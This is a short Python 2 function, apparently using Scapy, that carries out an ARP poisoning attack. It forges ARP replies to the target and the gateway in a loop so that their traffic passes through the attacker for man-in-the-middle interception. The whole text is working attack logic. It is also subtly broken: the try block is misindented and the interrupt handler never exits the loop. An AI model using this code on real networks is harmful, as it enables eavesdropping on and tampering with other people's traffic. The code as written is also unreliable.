def poison_target(gateway_ip,gateway_mac,target_ip,target_mac):
  poison_target = ARP()
  poison_target.op = 2
  poison_target.psrc = gateway_ip
  poison_target.pdst = target_ip
  poison_target.hwdst= target_mac
  poison_gateway = ARP()
  poison_gateway.op = 2
  poison_gateway.psrc = target_ip
  poison_gateway.pdst = gateway_ip
  poison_gateway.hwdst= gateway_mac
  
  print "[*] Beginning the ARP poison. [CTRL-C to stop]"
  
  while True:
  try:
    send(poison_target)
    send(poison_gateway)
    time.sleep(2)
  except KeyboardInterrupt:
    restore_target(gateway_ip,gateway_mac,target_ip,target_mac)
  print "[*] ARP Poison attack finished"
  return
